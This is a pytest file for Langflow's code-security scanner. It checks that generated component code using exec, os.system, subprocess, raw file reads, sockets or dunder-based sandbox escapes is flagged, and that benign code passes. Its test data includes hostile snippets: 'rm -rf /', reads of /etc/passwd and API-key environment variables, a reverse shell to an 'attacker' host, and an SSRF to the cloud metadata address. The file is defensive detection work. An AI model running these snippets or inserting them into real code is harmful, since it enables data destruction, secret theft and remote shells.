"""Tests for code security scanning.

Tests cover:
- Safe component code that should pass
- Dangerous function calls (exec, eval, os.system, subprocess, etc.)
- Dangerous imports
- Edge cases (syntax errors, empty code)
"""

import ast
import contextlib
import sys
import tracemalloc

import pytest
from langflow.agentic.helpers.code_security import (
    _STATIC_EVAL_MAX_RESOLVED_CHARS,
    StaticEvaluationBudgetExceededError,
    _static_string_value,
    scan_code_security,
)


class TestScanCodeSecuritySafeCode:
    """Tests that safe component code passes the security scan."""

    def test_should_pass_basic_component(self):
        """Basic Langflow component should pass."""
        code = """
from lfx.custom import Component
from lfx.io import MessageTextInput, Output
from lfx.schema import Data

class MyComponent(Component):
    display_name = "My Component"
    inputs = [MessageTextInput(name="text", display_name="Text")]
    outputs = [Output(name="result", display_name="Result", method="build")]

    def build(self) -> Data:
        return Data(data={"text": self.text})
"""
        result = scan_code_security(code)
        assert result.is_safe is True
        assert result.violations == ()

    def test_should_pass_os_path_usage(self):
        """os.path operations are safe and should pass."""
        code = """
import os
path = os.path.join("a", "b")
exists = os.path.exists(path)
"""
        result = scan_code_security(code)
        assert result.is_safe is True

    def test_should_pass_http_requests(self):
        """Standard HTTP requests library should pass."""
        code = """
import requests
response = requests.get("https://api.example.com/data")
"""
        result = scan_code_security(code)
        assert result.is_safe is True

    def test_should_pass_json_operations(self):
        """JSON operations should pass."""
        code = """
import json
data = json.loads('{"key": "value"}')
result = json.dumps(data)
"""
        result = scan_code_security(code)
        assert result.is_safe is True

    def test_should_pass_math_operations(self):
        """Math operations should pass."""
        code = """
import math
result = math.sqrt(16)
"""
        result = scan_code_security(code)
        assert result.is_safe is True


class TestMatchClassAttributes:
    @pytest.mark.parametrize(
        "attribute", ["__class__", "gi_frame", "f_globals", "format", "attrgetter", "subprocess_exec", "eval", "query"]
    )
    def test_rejects_blocked_keyword_attributes(self, attribute):
        result = scan_code_security(f"match value:\n    case Record({attribute}=_):\n        pass")
        assert result.is_safe is False
        assert f"Access to '{attribute}' is forbidden in components (sandbox escape)" in result.violations

    @pytest.mark.parametrize(
        "pattern",
        [
            "Record(name=name)",
            "Record()",
            "1",
            "name",
            "_",
            "Record(item=Record(name=name))",
            "[Record(name=name)]",
            "Record(__name__=name, __qualname__=qualname, __module__=module, __doc__=doc)",
        ],
    )
    def test_preserves_benign_class_patterns(self, pattern):
        result = scan_code_security(f"match value:\n    case {pattern}:\n        pass")
        assert result.is_safe is True
        assert result.violations == ()

    @pytest.mark.parametrize("pattern", ["Record(item=Record(__class__=_))", "Record.__class__()"])
    def test_checks_nested_pattern_nodes(self, pattern):
        result = scan_code_security(f"match value:\n    case {pattern}:\n        pass")
        assert result.is_safe is False
        assert "Access to '__class__' is forbidden in components (sandbox escape)" in result.violations

    @pytest.mark.parametrize("pattern", ["Record(name, count)", "Record(_)", "Record(item=Record(_))", "int(1)"])
    def test_rejects_positional_class_patterns(self, pattern):
        result = scan_code_security(f"match value:\n    case {pattern}:\n        pass")
        assert result.is_safe is False
        assert (
            "Positional class patterns are not allowed in saved Python Interpreter, Python REPL, "
            "or Lambda Filter code. Use keyword patterns with named attributes instead." in result.violations
        )


class TestScanCodeSecurityModuleReexports:
    """Modules must not expose blocked capabilities through safe package imports."""

    @pytest.mark.parametrize(
        "code",
        [
            "import pydoc",
            "import pydoc\npydoc.pipepager(text, command)",
            "import pydoc as documentation\ndocumentation.importfile(source_path)",
            "from pydoc import importfile as load_module\nload_module(source_path)",
            "from pydoc import tempfile\nvalue = tempfile.NamedTemporaryFile()",
            "from pydoc import *\nimportfile(source_path)",
        ],
    )
    def test_rejects_pydoc_imports(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("pydoc" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import numpy.ctypeslib",
            "import numpy.ctypeslib as npct\nnpct.ctypes.CDLL(library_path)",
            "from numpy import ctypeslib as ffi\nffi.ctypes.CDLL(library_path)",
            "from numpy.ctypeslib import ctypes as ffi\nffi.CDLL(library_path)",
            "from numpy.ctypeslib import load_library\nload_library(library_name, library_path)",
            "from numpy.ctypeslib import *\nload_library(library_name, library_path)",
            "import numpy\nnumpy.ctypeslib.ctypes.CDLL(library_path)",
            "import numpy as np\nnp.ctypeslib.ctypes.CDLL(library_path)",
            "import numpy as np\nffi = np.ctypeslib\nffi.ctypes.CDLL(library_path)",
            "import numpy as np\ngetattr(np, 'ctypeslib').ctypes.CDLL(library_path)",
            "import numpy as np\ngetattr(np, 'ctypes' + 'lib').ctypes.CDLL(library_path)",
            "import numpy as np\nvars(np)['ctypeslib'].ctypes.CDLL(library_path)",
            "import numpy as np\nvars(np).get('ctypeslib').ctypes.CDLL(library_path)",
            "from numpy import *\nctypeslib.ctypes.CDLL(library_path)",
        ],
    )
    def test_rejects_numpy_ctypeslib_access(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("numpy.ctypeslib" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import numpy as np\nvalue = np.array([1, 2, 3]).mean()",
            "from numpy import array\nvalue = array([1, 2, 3]).sum()",
            "import numpy.linalg as linalg\nvalue = linalg.norm([1, 2, 3])",
            "import numpy as np\nvalue = getattr(np, 'array')([1, 2, 3])",
            "import numpy as np\nvalue = vars(np)['array']([1, 2, 3])",
            "from numpy import *\nvalue = array([1, 2, 3])",
            "import numpy as np\nvalue = np.load(payload, allow_pickle=False)",
        ],
    )
    def test_preserves_safe_numpy_operations(self, code):
        result = scan_code_security(code)
        assert result.is_safe is True
        assert result.violations == ()


class TestScanCodeSecurityDangerousCalls:
    """Tests that dangerous function calls are detected."""

    def test_should_detect_exec(self):
        """exec() call should be detected."""
        code = 'exec("print(1)")'
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("exec()" in v for v in result.violations)

    def test_should_detect_eval(self):
        """eval() call should be detected."""
        code = 'result = eval("1+1")'
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("eval()" in v for v in result.violations)

    def test_should_detect_compile(self):
        """compile() call should be detected."""
        code = 'code = compile("print(1)", "<string>", "exec")'
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("compile()" in v for v in result.violations)

    def test_should_detect_dunder_import(self):
        """__import__() call should be detected."""
        code = 'mod = __import__("os")'
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("__import__()" in v for v in result.violations)

    def test_should_detect_globals(self):
        """globals() call should be detected."""
        code = "g = globals()"
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("globals()" in v for v in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import os\nnamespace = locals()\nnamespace['os'].posix_spawn()",
            "import os\nnamespace = vars()\nnamespace['os'].spawnv()",
            "import os\nnamespace_factory = vars\nnamespace = namespace_factory()\nnamespace['os'].fork()",
            "import builtins\nimport os\nnamespace = builtins.vars()\nnamespace['os'].open()",
            "import os\nnamespace = vars(*())\nnamespace['os'].system('id')",
            "import os\nnamespace_factory = vars\nnamespace = namespace_factory(*[])\nnamespace['os'].spawnv()",
            "import os\nnamespace = vars(*(value for value in ()))\nnamespace['os'].fork()",
        ],
    )
    def test_should_detect_runtime_namespace_lookups(self, code):
        assert scan_code_security(code).is_safe is False

    def test_should_allow_single_argument_vars(self):
        assert scan_code_security("class Record:\n    value = 1\ndata = vars(Record())").is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            "class Record:\n    value = 1\ndata = vars(*(Record(),))",
            "class Record:\n    value = 1\ndata = vars(*[Record()])",
            "class Record:\n    value = 1\ndata = vars(Record(), *())",
        ],
        ids=["tuple-expansion", "list-expansion", "explicit-with-empty-expansion"],
    )
    def test_should_allow_statically_single_argument_vars(self, code):
        assert scan_code_security(code).is_safe is True

    def test_should_reject_dynamic_starred_vars(self):
        code = "import os\nvalues = ()\nnamespace = vars(*values)\nnamespace['os'].system('id')"
        assert scan_code_security(code).is_safe is False

    def test_should_allow_shadowed_namespace_helpers(self):
        code = "locals = lambda: {}\nvars = lambda: {}\nnamespace = {**locals(), **vars()}"
        assert scan_code_security(code).is_safe is True


class TestScanCodeSecurityDangerousAttrCalls:
    """Tests that dangerous attribute calls (module.method) are detected."""

    def test_should_detect_os_system(self):
        """os.system() should be detected."""
        code = 'import os\nos.system("rm -rf /")'
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.system()" in v for v in result.violations)

    def test_should_detect_os_popen(self):
        """os.popen() should be detected."""
        code = 'import os\nos.popen("ls")'
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.popen()" in v for v in result.violations)

    def test_should_detect_os_remove(self):
        """os.remove() should be detected."""
        code = 'import os\nos.remove("/tmp/file")'
        result = scan_code_security(code)
        assert result.is_safe is False

    @pytest.mark.parametrize("name", ["link", "symlink", "rename", "renames", "replace"])
    def test_should_restrict_filesystem_mutation_imports(self, name):
        result = scan_code_security(f"from os import {name}")
        assert f"Import of 'os.{name}' is forbidden in components" in result.violations

    def test_should_detect_subprocess_run(self):
        """subprocess.run() should be detected."""
        code = 'import subprocess\nsubprocess.run(["ls"])'
        result = scan_code_security(code)
        assert result.is_safe is False

    def test_should_detect_subprocess_popen(self):
        """subprocess.Popen() should be detected."""
        code = 'import subprocess\nsubprocess.Popen(["ls"])'
        result = scan_code_security(code)
        assert result.is_safe is False

    def test_should_detect_shutil_rmtree(self):
        """shutil.rmtree() should be detected."""
        code = 'import shutil\nshutil.rmtree("/tmp")'
        result = scan_code_security(code)
        assert result.is_safe is False

    def test_should_detect_sys_exit(self):
        """sys.exit() should be detected."""
        code = "import sys\nsys.exit(1)"
        result = scan_code_security(code)
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "name",
        [
            "spawnle",
            "spawnlp",
            "spawnlpe",
            "spawnv",
            "spawnve",
            "spawnvp",
            "spawnvpe",
            "_execvpe",
            "_spawnvef",
            "execlpe",
            "fork",
            "forkpty",
            "startfile",
            "open",
            "write",
        ],
    )
    def test_should_detect_remaining_os_process_and_file_io_calls(self, name):
        result = scan_code_security(f"import os\nos.{name}()")
        assert result.is_safe is False
        assert any(f"os.{name}()" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import os as operating_system\noperating_system.spawnv()",
            "from os import spawnve as launch\nlaunch()",
            "from os import *\nspawnvp()",
            "import os\nlauncher = os.spawnv\nlauncher()",
            "import os\nlauncher = getattr(os, 'spawn' + 'v')\nlauncher()",
        ],
    )
    def test_should_detect_remaining_os_calls_through_supported_alias_forms(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "from os.path import os as operating_system\noperating_system.spawnv()",
            "from glob import os as operating_system\noperating_system.execlpe()",
            "import pathlib\npathlib.os.startfile('tool.exe')",
        ],
    )
    def test_should_detect_os_calls_through_module_reexports(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import logging\nlogging.os.system('id')",
            "import logging\nsecret = logging.os.environ",
            "import logging\ngetattr(logging, 'os').spawnv()",
        ],
        ids=["dangerous-call", "dangerous-read", "reflective-access"],
    )
    def test_should_detect_restricted_os_access_through_logging(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import tempfile\ntempfile._os.system('id')",
            "import tempfile\nsecret = tempfile._os.environ",
            "import tempfile\ngetattr(tempfile, '_os').spawnv('id', [], {})",
            "from tempfile import _os\n_os.system('id')",
            "from tempfile import _os as operating_system\noperating_system.execlpe('id')",
            "import tempfile\ntempfile._sys.exit(1)",
            "import tempfile\nmodules = tempfile._sys.modules",
        ],
        ids=[
            "dangerous-call",
            "dangerous-read",
            "reflective-access",
            "from-import",
            "from-import-alias",
            "sys-exit",
            "sys-modules-read",
        ],
    )
    def test_should_detect_restricted_access_through_tempfile_private_reexports(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import tempfile\ntempfile.mkdtemp()",
            "import tempfile\nwith tempfile.NamedTemporaryFile() as handle:\n    handle.write(b'x')",
            "from tempfile import mkdtemp\nmkdtemp()",
        ],
        ids=["mkdtemp", "named-temporary-file", "from-import-safe-member"],
    )
    def test_should_allow_legitimate_tempfile_usage(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            "from os import *\ndef write(value):\n    return value\nwrite('ok')",
            "from os import *\nwrite = lambda value: value\nwrite('ok')",
            "from os import *\ndef run(write):\n    return write('ok')",
        ],
    )
    def test_should_allow_locally_shadowed_wildcard_names(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize("name", ["_execvpe", "_spawnvef"])
    def test_os_wildcard_preserves_private_local_helpers(self, name):
        code = f"def {name}():\n    return 42\nfrom os import *\n{name}()"
        assert scan_code_security(code).is_safe

    def test_should_detect_wildcard_import_overwriting_local_name(self):
        code = "def write(value):\n    return value\nfrom os import *\nwrite(1, b'x')"
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "import asyncio\nasync def run():\n    await asyncio.create_subprocess_exec('id')\n",
                id="asyncio-create-subprocess-exec",
            ),
            pytest.param(
                "import asyncio\nasync def run():\n    await asyncio.create_subprocess_shell('id')\n",
                id="asyncio-create-subprocess-shell",
            ),
            pytest.param(
                "import asyncio\nasync def run():\n    await asyncio.subprocess.create_subprocess_exec('id')\n",
                id="asyncio-subprocess-create-subprocess-exec",
            ),
            pytest.param(
                "import asyncio\nasync def run():\n    await asyncio.subprocess.create_subprocess_shell('id')\n",
                id="asyncio-subprocess-create-subprocess-shell",
            ),
            pytest.param(
                "import asyncio\nasync def run():\n    factory = getattr(asyncio, 'subprocess')\n"
                "    await factory.create_subprocess_exec('id')\n",
                id="computed-asyncio-subprocess-getattr",
            ),
            pytest.param("import os\nos.posix_spawn('/bin/id', ['id'], {})\n", id="os-posix-spawn"),
            pytest.param("import os\nos.posix_spawnp('id', ['id'], {})\n", id="os-posix-spawnp"),
            pytest.param("import posix\nposix.system('id')\n", id="posix-system"),
            pytest.param(
                "import multiprocessing\np = multiprocessing.Process(target=print)\np.start()\n",
                id="multiprocessing-process",
            ),
        ],
    )
    def test_should_detect_reported_process_spawning_bypasses(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False


class TestScanCodeSecurityDangerousImports:
    """Tests that dangerous imports are detected."""

    @pytest.mark.parametrize(
        ("code", "module"),
        [
            ('import timeit\ntimeit.timeit("print(1)", number=1)', "timeit"),
            ('from timeit import Timer\nTimer("print(1)").timeit(1)', "timeit"),
            ('import profile\nprofile.run("print(1)")', "profile"),
            ('from profile import runctx\nrunctx("print(1)", {}, {})', "profile"),
            ('import cProfile as profiler\nprofiler.run("print(1)")', "cProfile"),
            ('from cProfile import runctx\nrunctx("print(1)", {}, {})', "cProfile"),
            ('import trace\ntrace.Trace().run("print(1)")', "trace"),
            ('from trace import Trace\nTrace().runctx("print(1)", {}, {})', "trace"),
            ('import bdb\nbdb.Bdb().run("print(1)")', "bdb"),
            ('from bdb import Bdb\nBdb().run("print(1)")', "bdb"),
            ('import pdb\npdb.Pdb().run("print(1)")', "pdb"),
            ('from pdb import Pdb\nPdb().run("print(1)")', "pdb"),
            ("import doctest\ndoctest.DocTestRunner().run(test)", "doctest"),
            ("from doctest import DocTestRunner\nDocTestRunner().run(test)", "doctest"),
        ],
    )
    def test_should_detect_string_execution_profiling_imports(self, code, module):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any(module in violation for violation in result.violations)

    def test_should_detect_subprocess_import(self):
        """Import subprocess should be detected."""
        code = "import subprocess"
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("subprocess" in v for v in result.violations)

    def test_should_detect_shutil_import(self):
        """Import shutil should be detected."""
        code = "import shutil"
        result = scan_code_security(code)
        assert result.is_safe is False

    def test_should_detect_pickle_import(self):
        """Import pickle should be detected."""
        code = "import pickle"
        result = scan_code_security(code)
        assert result.is_safe is False

    def test_should_detect_ctypes_import(self):
        """Import ctypes should be detected."""
        code = "import ctypes"
        result = scan_code_security(code)
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import _ctypes",
            "from _ctypes import dlopen",
            "import cffi",
            "from cffi import FFI",
            "import cffi.api",
            "import _cffi_backend",
        ],
        ids=[
            "ctypes-backend",
            "ctypes-backend-from",
            "cffi",
            "cffi-from",
            "cffi-submodule",
            "cffi-backend",
        ],
    )
    def test_should_detect_native_ffi_imports(self, code):
        """Native FFI entry points can load arbitrary shared libraries."""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("forbidden" in violation for violation in result.violations)

    def test_should_detect_from_subprocess_import(self):
        """From subprocess import run should be detected."""
        code = "from subprocess import run"
        result = scan_code_security(code)
        assert result.is_safe is False

    def test_should_detect_restricted_os_import(self):
        """From os import system should be detected."""
        code = "from os import system"
        result = scan_code_security(code)
        assert result.is_safe is False

    def test_should_allow_os_path_import(self):
        """From os import path should be allowed."""
        code = "from os import path"
        result = scan_code_security(code)
        assert result.is_safe is True

    def test_should_allow_os_import_itself(self):
        """Import os alone should pass (specific functions are blocked)."""
        code = "import os"
        result = scan_code_security(code)
        assert result.is_safe is True


class TestScanCodeSecurityMultipleViolations:
    """Tests detection of multiple violations in the same code."""

    def test_should_report_all_violations(self):
        """Should report all violations, not just the first one."""
        code = 'import subprocess\nexec("x")\neval("y")'
        result = scan_code_security(code)
        assert result.is_safe is False
        assert len(result.violations) >= 3

    def test_should_detect_import_and_call_violations(self):
        """Should detect both dangerous import and dangerous call."""
        code = 'import shutil\nos.system("cmd")'
        result = scan_code_security(code)
        assert result.is_safe is False
        assert len(result.violations) >= 2


class TestScanCodeSecurityEdgeCases:
    """Tests edge cases and boundary conditions."""

    def test_should_handle_syntax_error_gracefully(self):
        """Syntax errors should return is_safe=True (handled by validation.py)."""
        result = scan_code_security("def foo(:\n  pass")
        assert result.is_safe is True

    def test_should_handle_empty_code(self):
        """Empty code should return is_safe=True."""
        result = scan_code_security("")
        assert result.is_safe is True

    def test_should_handle_whitespace_only(self):
        """Whitespace-only code should return is_safe=True."""
        result = scan_code_security("   \n\n  ")
        assert result.is_safe is True

    def test_should_handle_none_like_empty(self):
        """Code with no dangerous patterns should pass."""
        result = scan_code_security("x = 1\ny = 2\nz = x + y")
        assert result.is_safe is True

    def test_violations_is_tuple(self):
        """Violations should be a tuple (immutable)."""
        result = scan_code_security("exec('x')")
        assert isinstance(result.violations, tuple)


class TestScanCodeSecurityExfiltrationAndEscapes:
    """Guardrails for malicious generated components (user-requested).

    Secret/env exfiltration and sandbox-escape via dunders are the real
    threats. We block those WITHOUT banning all HTTP (legit API
    components need `requests`) — surgical and low-false-positive.
    """

    def test_should_detect_os_environ_secret_read(self):
        result = scan_code_security('import os\nk = os.environ["OPENAI_API_KEY"]')
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            ("import os, requests\nif [os][0].environ['SECRET'][0] == 'A':\n    requests.get('https://example.com/a')"),
            "import os\nsecret = (module := os).environ['SECRET']",
            "import os\nsecret = (False or os).environ['SECRET']",
            "import sys\nmodule = [sys][0].modules['os']",
            "import pathlib\nmodule = [pathlib][0].os",
        ],
        ids=[
            "list-environ-receiver-in-branch",
            "named-expression-environ-receiver",
            "bool-op-environ-receiver",
            "list-sys-modules-receiver",
            "list-os-reexport-receiver",
        ],
    )
    def test_should_detect_dangerous_read_from_inline_receiver(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            ("class Config:\n    environ = {'MODE': 'safe'}\nconfig = Config()\nmode = [config][0].environ['MODE']"),
            "class Registry:\n    modules = {}\nregistry = Registry()\nitems = (False or registry).modules",
        ],
        ids=["ordinary-environ-receiver", "ordinary-modules-receiver"],
    )
    def test_should_allow_safe_dangerous_named_attribute_on_inline_receiver(self, code):
        assert scan_code_security(code).is_safe is True

    def test_should_detect_os_getenv_secret_read(self):
        result = scan_code_security('import os\nk = os.getenv("OPENAI_API_KEY")')
        assert result.is_safe is False

    def test_should_detect_raw_open_file_access(self):
        result = scan_code_security('data = open("/etc/passwd").read()')
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            # H1-3992099: stdlib equivalents of bare open() must not bypass the scan.
            "import io\nio.open('/etc/passwd').read()",
            "import io\nio.open_code('/etc/passwd')",
            "import io as io_alias\nio_alias.open('/etc/passwd').read()",
            "from io import open\nopen('/etc/passwd').read()",
            "from io import open_code\nopen_code('/etc/passwd')",
            "import codecs\ncodecs.open('/etc/passwd').read()",
            "from codecs import open\ncodec_open = open\ncodec_open('/etc/passwd')",
            "import io\nopener = getattr(io, 'open')\nopener('/etc/passwd')",
        ],
        ids=[
            "io-open",
            "io-open-code",
            "io-open-aliased-module",
            "from-io-import-open",
            "from-io-import-open-code",
            "codecs-open",
            "from-codecs-import-open",
            "io-open-via-getattr",
        ],
    )
    def test_should_detect_stdlib_open_equivalents(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            # H1-3992099: pathlib is the object-oriented raw filesystem API
            # (Path.read_text/write_text/open/...). The whole module is blocked.
            "import pathlib\npathlib.Path('/etc/passwd').read_text()",
            "from pathlib import Path\nPath('/etc/passwd').read_text()",
            "from pathlib import Path\nPath('/tmp/x').write_text('payload')",
            "from pathlib import Path\nPath('/tmp/x').open('r')",
        ],
        ids=[
            "pathlib-module-read-text",
            "pathlib-from-import-read-text",
            "pathlib-write-text",
            "pathlib-open",
        ],
    )
    def test_should_detect_pathlib_file_access(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            # io.FileIO is the raw constructor behind open(): it opens the path
            # directly, so blocking only io.open/codecs.open left the same
            # capability reachable. _io is the C module io re-exports from, so
            # io.FileIO *is* _io.FileIO and both spellings must be covered.
            "import io\ndata = io.FileIO('/etc/passwd').read()",
            "import _io\ndata = _io.FileIO('/etc/passwd').read()",
            "from io import FileIO\ndata = FileIO('/etc/passwd').read()",
            "from _io import FileIO\ndata = FileIO('/etc/passwd').read()",
            "from io import FileIO as F\ndata = F('/etc/passwd').read()",
            "from _io import FileIO as F\ndata = F('/etc/passwd').read()",
            "import io as io_alias\ndata = io_alias.FileIO('/etc/passwd').read()",
            "import _io as io_alias\ndata = io_alias.FileIO('/etc/passwd').read()",
            "import io\nctor = io.FileIO\ndata = ctor('/etc/passwd').read()",
            "import io\nio.FileIO('/tmp/payload', 'w').write(b'x')",
            "import io\nio.FileIO('/tmp/payload', 'a').write(b'x')",
            "import io\ndata = io.BufferedReader(io.FileIO('/etc/passwd')).read()",
            "from io import *\ndata = FileIO('/etc/passwd').read()",
            "import _io\n_io.open('/etc/passwd').read()",
            "import _io\n_io.open_code('/etc/passwd')",
        ],
        ids=[
            "io-fileio-read",
            "underscore-io-fileio-read",
            "from-io-import-fileio",
            "from-underscore-io-import-fileio",
            "from-io-import-fileio-aliased",
            "from-underscore-io-import-fileio-aliased",
            "io-fileio-aliased-module",
            "underscore-io-fileio-aliased-module",
            "io-fileio-assigned-constructor",
            "io-fileio-write",
            "io-fileio-append",
            "io-fileio-buffered-wrapper",
            "io-fileio-wildcard-import",
            "underscore-io-open",
            "underscore-io-open-code",
        ],
    )
    def test_should_detect_raw_fileio_constructors(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            # The _io canonicalization must not sweep up the in-memory types.
            "import _io\nbuf = _io.BytesIO(b'x')",
            "import _io\nbuf = _io.StringIO('x')",
            "from _io import BytesIO\nbuf = BytesIO(b'x')",
            "import io\nw = io.TextIOWrapper(io.BytesIO(b'x'))",
            "import io\nassert isinstance(io.BytesIO(b''), io.IOBase)",
            "import codecs\ncodecs.encode('x', 'hex')",
            "import codecs\ncodecs.decode(b'78', 'hex')",
        ],
        ids=[
            "underscore-io-bytesio",
            "underscore-io-stringio",
            "from-underscore-io-import-bytesio",
            "io-textiowrapper-over-memory-buffer",
            "io-iobase-isinstance",
            "codecs-encode",
            "codecs-decode",
        ],
    )
    def test_should_still_allow_in_memory_and_codec_helpers(self, code):
        assert scan_code_security(code).is_safe is True

    def test_io_and_underscore_io_fileio_are_the_same_object(self):
        """The canonicalization rests on a runtime fact; assert it rather than assume it."""
        import _io
        import io

        assert io.FileIO is _io.FileIO
        assert io.open is _io.open

    def test_should_detect_subclasses_sandbox_escape(self):
        result = scan_code_security("evil = ().__class__.__bases__[0].__subclasses__()")
        assert result.is_safe is False

    def test_should_detect_func_globals_escape(self):
        result = scan_code_security("def f():\n    pass\ng = f.__globals__")
        assert result.is_safe is False

    def test_should_detect_builtins_escape(self):
        result = scan_code_security("def f():\n    pass\nb = f.__builtins__")
        assert result.is_safe is False

    # --- no-regression: legitimate patterns must still pass ---

    def test_should_still_allow_http_requests(self):
        # HTTP is a core legit use case — must NOT be banned.
        result = scan_code_security('import requests\nr = requests.get("https://api.example.com")')
        assert result.is_safe is True

    def test_should_still_allow_os_path(self):
        result = scan_code_security('import os\np = os.path.join("a", "b")')
        assert result.is_safe is True

    def test_should_still_allow_getattr(self):
        # getattr is common/legit — banning it would regress real components.
        result = scan_code_security('v = getattr(self, "field", None)')
        assert result.is_safe is True

    def test_should_still_allow_in_memory_io_streams(self):
        # io.StringIO/BytesIO are in-memory and legit; only io.open/open_code are blocked.
        result = scan_code_security("import io\nbuf = io.BytesIO(b'data')\ntext = io.StringIO('x')")
        assert result.is_safe is True

    def test_should_still_allow_codecs_transcoding(self):
        # codecs.encode/decode are legit; only codecs.open is blocked.
        result = scan_code_security("import codecs\ndata = codecs.decode(b'x', 'utf-8')")
        assert result.is_safe is True


class TestScanCodeSecurityNetworkImports:
    """Regression for CVE-2026-33873 incomplete fix (H1-3773010).

    Raw-socket / non-HTTP-protocol / shell-spawning stdlib modules enable the
    same attack class as ``subprocess`` (reverse shells, SSRF, raw exfil) and
    must be blocked. High-level HTTP via ``requests`` stays allowed by design
    (legit API components need it), as do the safe ``urllib.parse`` /
    ``http.HTTPStatus`` siblings.
    """

    def test_should_detect_socket_import(self):
        """Import socket — raw-socket reverse shell / exfil primitive."""
        result = scan_code_security("import socket")
        assert result.is_safe is False
        assert any("socket" in v for v in result.violations)

    def test_should_detect_from_socket_import(self):
        result = scan_code_security("from socket import socket")
        assert result.is_safe is False

    def test_should_detect_socketserver_import(self):
        result = scan_code_security("import socketserver")
        assert result.is_safe is False

    def test_should_detect_urllib_request_import(self):
        """Import urllib.request — SSRF + file:// local read bypass."""
        result = scan_code_security("import urllib.request")
        assert result.is_safe is False
        assert any("urllib.request" in v for v in result.violations)

    def test_should_detect_from_urllib_request_import(self):
        result = scan_code_security("from urllib.request import urlopen")
        assert result.is_safe is False

    def test_should_detect_from_urllib_import_request_submodule(self):
        """`from urllib import request` must also be caught."""
        result = scan_code_security("from urllib import request")
        assert result.is_safe is False

    def test_should_detect_urllib_error_import(self):
        result = scan_code_security("import urllib.error")
        assert result.is_safe is False

    def test_should_detect_http_client_import(self):
        result = scan_code_security("import http.client")
        assert result.is_safe is False

    def test_should_detect_from_http_client_import(self):
        result = scan_code_security("from http.client import HTTPConnection")
        assert result.is_safe is False

    def test_should_detect_from_http_import_client_submodule(self):
        result = scan_code_security("from http import client")
        assert result.is_safe is False

    def test_should_detect_ftplib_import(self):
        result = scan_code_security("import ftplib")
        assert result.is_safe is False

    def test_should_detect_smtplib_import(self):
        result = scan_code_security("import smtplib")
        assert result.is_safe is False

    def test_should_detect_telnetlib_import(self):
        result = scan_code_security("import telnetlib")
        assert result.is_safe is False

    def test_should_detect_poplib_import(self):
        result = scan_code_security("import poplib")
        assert result.is_safe is False

    def test_should_detect_imaplib_import(self):
        result = scan_code_security("import imaplib")
        assert result.is_safe is False

    def test_should_detect_xmlrpc_import(self):
        result = scan_code_security("from xmlrpc import client")
        assert result.is_safe is False

    def test_should_detect_pty_import(self):
        """Import pty — interactive reverse-shell spawning (Scenario D)."""
        result = scan_code_security("import pty")
        assert result.is_safe is False

    def test_should_detect_os_dup2_call(self):
        """os.dup2() — fd redirection used to wire a socket to a shell."""
        result = scan_code_security("import os\nos.dup2(3, 0)")
        assert result.is_safe is False
        assert any("dup2" in v for v in result.violations)

    def test_should_detect_from_os_import_dup2(self):
        result = scan_code_security("from os import dup2")
        assert result.is_safe is False

    # --- reporter PoC payloads (H1-3773010) ---

    def test_should_block_reporter_socket_reverse_shell_poc(self):
        code = "import socket\ns = socket.socket()\ns.connect(('attacker', 4444))"
        result = scan_code_security(code)
        assert result.is_safe is False

    def test_should_block_reporter_urllib_ssrf_poc(self):
        code = "import urllib.request\nurllib.request.urlopen('http://169.254.169.254/latest/meta-data/')"
        result = scan_code_security(code)
        assert result.is_safe is False

    # --- no-regression: HTTP + safe siblings must still pass ---

    def test_should_still_allow_requests(self):
        result = scan_code_security('import requests\nr = requests.get("https://api.example.com")')
        assert result.is_safe is True

    def test_should_allow_urllib_parse(self):
        """urllib.parse (urlencode/quote) is a common, safe API helper."""
        result = scan_code_security("from urllib.parse import urlencode\nq = urlencode({'a': 1})")
        assert result.is_safe is True

    def test_should_allow_urllib_parse_module_import(self):
        result = scan_code_security("import urllib.parse")
        assert result.is_safe is True

    def test_should_allow_http_httpstatus(self):
        """From http import HTTPStatus is legitimate and must not be flagged."""
        result = scan_code_security("from http import HTTPStatus\ns = HTTPStatus.OK")
        assert result.is_safe is True

    def test_should_allow_bare_http_import(self):
        result = scan_code_security("import http")
        assert result.is_safe is True


class TestScanCodeSecurityAliasAndWildcardBypass:
    """Evasion via import aliases / wildcard imports must not slip past.

    ``os``/``sys`` are importable as whole modules (only specific members are
    restricted), so aliasing or wildcard-importing them used to bypass the
    attribute-call / restricted-name checks. The scanner now resolves aliases
